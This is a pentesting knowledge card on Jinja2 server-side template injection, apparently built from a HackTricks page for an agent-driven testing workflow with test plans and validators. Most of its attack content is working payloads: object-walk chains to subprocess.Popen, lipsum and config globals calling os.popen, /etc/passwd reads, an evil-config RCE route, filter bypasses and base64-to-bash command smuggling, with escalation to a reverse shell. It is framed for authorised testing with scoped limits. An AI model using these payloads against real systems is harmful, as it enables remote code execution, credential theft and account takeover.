# Jinja2 Server-Side Template Injection

`pentesting-web/ssti-server-side-template-injection/jinja2-ssti.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/ssti-server-side-template-injection/jinja2-ssti.md)

> When an attacker controls Jinja2 template SOURCE (not just a value passed to a fixed template), object-walking from always-reachable globals reaches <class 'object'>.__subclasses__() or global __builtins__ to read/write files and achieve RCE.

## Fire when you see (fingerprints)
- Flask/Python app using render_template_string or jinja2.Template on attacker-influenced input
- Math canary {{7*7}} returns 49 (or {{7*'7'}} => 7777777 for Jinja/Twig distinction)
- Error tracebacks mentioning jinja2, SandboxedEnvironment, or Template
- Reflected template syntax {{ }} / {% %} that evaluates server-side
- Data-processing/dataset services resolving attacker paths (fsspec reference:// / data: protocols)


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *do:* confirm a server-side Jinja2/Python surface — inject the math canary `{{7*7}}` into a reflecting field and look for `49`; disambiguate engine with `{{7*'7'}}` (Jinja ⇒ `7777777`, Twig ⇒ `49`) · *expect:* `49` rendered server-side · *→* pass: P0.2 · fail: value echoed literally ⇒ no server-side template eval here, stop.
- [P0.2] controlled account; proxy on; baseline the reflecting field with an inert marker so you can diff the evaluated response.

**P1 · Surface mapping**
- [P1.1] enumerate fields reflected into a SERVER-rendered template: display-name/profile, search, filenames, error pages, export/label/report builders, and any email/notification template editor. One line per surface.
- [P1.2] map deferred sinks — data-pipeline/dataset services resolving attacker paths (fsspec `reference://` / `data:`) that later render `key`/`url`/`template` fields with `jinja2.Template`.
- [P1.3] classify each: SOURCE-controlled (attacker owns the template string ⇒ SSTI) vs value interpolated into a FIXED template (not SSTI — drop it). Core requirement, card Notes.

**P2 · Detection probes**
- [P2.1] *do:* `{{7*7}}` and the statement-tag forms `{% print(7*7) %}` / `{% if 7*7==49 %}OK{% endif %}` · *expect:* `49`/`OK` · *→* pass: P3 · fail: `{{ }}` filtered ⇒ pivot to statement tags / `request|attr(...)` (see Bypasses), then retry.
- [P2.2] *do:* `{{ config }}` · *expect:* Flask config/env dump · *→* records an info-leak floor and feeds P5.1.
- [P2.3] *do:* `{% debug %}` · *expect:* context + available filters/tests dumped (Debug Extension on) · *→* enumerates usable globals for P4.
- [P2.4] *do:* sandbox probe — benign object-walk `{{ ().__class__ }}` · *expect:* class repr (plain `jinja2.Template`, object-walk open) vs `SecurityError`/blocked (`SandboxedEnvironment`) · *→* routes the P4 payload choice.

**P3 · Confirmation**
- [P3.1] *do:* baseline literal vs injected `{{31337*1337}}` (unique arithmetic) · *expect:* its precomputed product (not a coincidental `49`) rendered exactly · *→* proves deterministic server-side evaluation. pass: P4.

**P4 · Exploitation ladder**
- [P4.1] *do:* blind/boolean read primitive `{% if 'uid=' in lipsum.__globals__['os'].popen('id').read() %}YES{% endif %}` · *expect:* `YES` · *→* pass: P4.2. Floor: read-only `id`.
- [P4.2] *do:* object-walk to a SINGLE benign file read — `().__class__.__base__.__subclasses__()` → the file/`Popen` class, read `/etc/hostname` (prefer NAME-matching `warning` over fixed indices, Notes) · *expect:* file contents · *→* pass: P4.3. Floor: one benign file, never mass `/etc/passwd`-style dumps.
- [P4.3] *do:* RCE — `{% print(lipsum.__globals__['os'].popen('id').read()) %}` (bare Template) or the `config.__class__.from_envvar.__globals__...import os` route in Payloads · *expect:* command output in response · *→* RCE confirmed. Floor: operator-fires; benign `id`/`hostname`; single proof, stop.

**P5 · Escalation & chaining**
- [P5.1] dump `{{ config }}` / env for `SECRET_KEY` → forge/sign Flask session cookies → account takeover; pivot condition = `SECRET_KEY` present. Reference the `ato` chain.
- [P5.2] RCE → reverse shell (popen python3 one-liner, Escalation) ONLY if scope explicitly allows and operator fires; otherwise stop at the single-command proof. Browser-context output → XSS via the `|safe` filter (Related).
- [P5.3] deferred/background RCE across the data-pipeline trust boundary — pivot: a `{{7*7}}` canary placed in a `reference://...::data:` `key` field renders to `49`, proving the untrusted path reaches Jinja.

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture: baseline vs `{{7*7}}=49` and the unique-arithmetic confirm (the one changed variable), blind-boolean `YES`, single benign file-read, one `id`/`hostname` output, redacted `config`/`SECRET_KEY` leak, raw req/resp, screenshot/HAR. Run 8-gate. Severity = **RCE** if a command landed; else **SSTI (eval-only)** or **info-disclosure** (`config`). Honest ceiling.

**P7 · Write-back**
- record confirmed (eval / file-read / RCE) / refuted (literal echo, or SandboxedEnvironment held) / blocked-by-control (sandbox/WAF) + evidence ref to this card's results and engagement memory; note the winning bypass (statement tags, `attr()`, Fenjing output) for reuse. Refutations first-class.


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** a clean-context validator replays an inert marker vs the injected expression into the SAME template-SOURCE field. Confirm order: (1) EVAL — `{{7*7}}` renders `49` (or `{% if 7*7==49 %}OK{% endif %}` / `{% print(7*7) %}` when `{{ }}` is filtered) where the baseline shows the literal, proving server-side evaluation; (2) EXEC — a blind boolean `{% if 'uid=' in lipsum.__globals__['os'].popen('id').read() %}YES{% endif %}`→`YES`, OR benign command output / a unique-token OOB callback, present only under injection. The arithmetic differential sets the eval floor; the `uid=`/OOB sets the RCE ceiling — never claim RCE off a `49` alone.
- **Success shapes:** eval = `{{7*7}}`→`49` and the statement-tag forms (`{% print %}`/`{% if %}`/`{% set %}`/`{% with %}`/`{% for %}`) when braces are filtered; the bypass forms `request|attr(request.args.c)&c=__class__`, `\x5f\x5f`-escaped and `attr([..]|join)` access when chars are filtered — a filtered `{{ }}` is NOT a negative while a statement tag or `attr()` path still evals; exec via object-walk (`().__class__.__base__.__subclasses__()` → the file class read `/etc/hostname`, or `subprocess.Popen` — prefer NAME-matching `warning` over env-dependent indices like `[40]`/`[276]`/`[396]`), bare-`Template` globals (`lipsum`/`cycler`/`joiner`/`namespace`), or `config.__class__.from_envvar.__globals__.__builtins__.__import__('os')` / `import_string('os')`; output → Linux `uid=`/`gid=` (from `id`). A real `SandboxedEnvironment` that blocks the object-walk while a bare `Template` would not is a per-environment shape, not a global negative.
- **Benign proof (floor):** arithmetic / `YES` boolean first; ONE benign file read (`/etc/hostname`, never `/etc/passwd`-class or app secrets — one redacted line then stop); one `id`/`hostname` command, operator-fired; a `{{config}}` dump is redacted (`SECRET_KEY` noted, not exfiltrated further). No destructive gadget, no reverse shell, no `/tmp/evilconfig.cfg` write beyond a single proof.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: Critical — RCE once a command lands (OOB or `uid=`); eval-only (arithmetic rendered, object-walk held by a real sandbox) is lower (SSTI-eval confirmed, exec `unreached` / blocked-by-control); a `{{config}}` `SECRET_KEY` leak is info-disclosure that feeds the Flask-cookie-forge → ATO chain (scored on what it unlocks).
- **Fallback:** clean deterministic oracle (`{{7*7}}`→`49` eval differential + `uid=` boolean / per-OS command output / unique-token OOB callback).

**Dedup:** per-input · key = each field whose value lands in template SOURCE (host + route-template + the injected field, incl. the deferred fsspec `reference://…::data:` `key`/`url`/`template` sink) — each injectable source is its own fix (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Inject {{7*7}} and {% print(7*7) %} / {% if 7*7==49 %}OK{% endif %} and look for evaluated 49/OK
- {% debug %} (if Debug Extension enabled) dumps context, available filters and tests
- {{ config }} dumps all Flask config/env variables
- Determine SandboxedEnvironment vs plain jinja2.Template — sandbox may block object-walking payloads
- Blind/boolean primitive: {% if 'uid=' in lipsum.__globals__['os'].popen('id').read() %}YES{% endif %}


## Exploitation
- Reach object class via a base object then __base__ / __mro__[-1] / mro()[-1]: e.g. ().__class__.__base__, dict.mro()[-1]
- Call __subclasses__() to enumerate all loaded classes, then index the file class (read/write) or subprocess.Popen (RCE)
- {{''.__class__.mro()[1].__subclasses__()[396]('id',shell=True,stdout=-1).communicate()[0]}}
- Index-free RCE: iterate subclasses matching 'warning' then x()._module.__builtins__['__import__']('os').popen(cmd).read()
- Without <class object>: from request/config globals reach __globals__.__builtins__.__import__('os') or config.__class__.from_envvar.__globals__
- Bare Template() globals (no config/request): abuse lipsum, cycler, joiner, namespace — e.g. lipsum.__globals__['os'].popen('id').read()
- Evil-config RCE: write /tmp/evilconfig.cfg with RUNCMD=check_output, config.from_pyfile(), then config['RUNCMD'](cmd,shell=True)
- fsspec deferred sink: reference://*::data:application/json,<spec> renders templates/key/url fields with jinja2.Template; {{7*7}} canary in key shows untrusted path reaches Jinja


## Escalation
- Arbitrary file read/write -> RCE -> reverse shell (popen python3 socket one-liner)
- Leak secrets via {{ config }} / env dump before RCE
- Deferred/background RCE via protocol-to-template trust boundary in data pipelines


## Bypasses
- Statement tags when {{ }} blocked: {% print %}, {% with %}, {% if %}, {% set %}, {% for %}
- Access attrs without quotes/_/[/]: request|attr('__class__'), request['\x5f\x5fclass\x5f\x5f'], attr(["_"*2,'class','_'*2]|join)
- Pull forbidden strings from request.headers/args/query_string: request|attr(request.args.c) with ?c=__class__
- Without {{ . [ ] }} _ : {%with a=request|attr('application')|attr('\x5f\x5fglobals\x5f\x5f')|...%}{%print(a)%}{%endwith%}
- ${IFS} to replace spaces in shell command; base64 | base64 -d | bash to smuggle payloads
- safe filter to bypass Flask HTML auto-escaping: {{'<script>...'|safe}}
- Fenjing tool auto-fuzzes filters to find bypasses


## Payloads
```
{{7*7}}
{{config}}
{{''.__class__.__mro__[1].__subclasses__()[40]('/etc/passwd').read()}}
{{ dict.mro()[-1].__subclasses__()[276](request.args.cmd,shell=True,stdout=-1).communicate()[0].strip() }}
{% print(lipsum.__globals__['os'].popen('id').read()) %}
{{ config.__class__.from_envvar.__globals__.__builtins__.__import__('os').popen('ls').read() }}
{{ config.__class__.from_envvar.__globals__.import_string('os').popen('ls').read() }}
request|attr(request.args.c) &c=__class__
```


## Tools
- Fenjing (github.com/Marven11/Fenjing) — WAF-bypass fuzzer/interactive console for Jinja SSTI
- PayloadsAllTheThings SSTI


## Notes
- Core requirement is control over template SOURCE, not merely a value interpolated into a fixed template
- A real SandboxedEnvironment enforces attribute restrictions that plain jinja2.Template does not
- Subclass indices (e.g. [40],[396],[276]) are environment-dependent — prefer name-matching (warning) over fixed indices
- Dataset Viewer later allowlisted only hf/s3/zip/file/local, excluding the reference/data route


## Related
- ssti-server-side-template-injection (index)
- generic-methodologies-and-resources/python/bypass-python-sandboxes
- XSS (via safe filter)
